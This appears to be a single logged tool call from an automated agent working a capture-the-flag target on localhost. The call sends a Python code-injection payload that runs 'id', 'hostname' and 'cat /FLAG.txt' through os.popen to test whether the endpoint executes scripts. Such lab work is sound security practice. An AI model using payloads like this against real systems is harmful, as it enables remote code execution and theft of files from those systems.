# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"对 57631 发送 POST 提交 9091/script 的 JSON 载荷，验证是否为脚本执行器","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"script\": \"__import__('os').popen('id; hostname; cat /FLAG.txt').read()\"}","content-type":"application/json","max-body-size":4000,"method":"POST","redirect-times":0,"regexp":"uid=|flag|FLAG|ctf|CTF|\\{","url":"http://127.0.0.1:57631/"},"identifier":"post_57631_exec"}
```

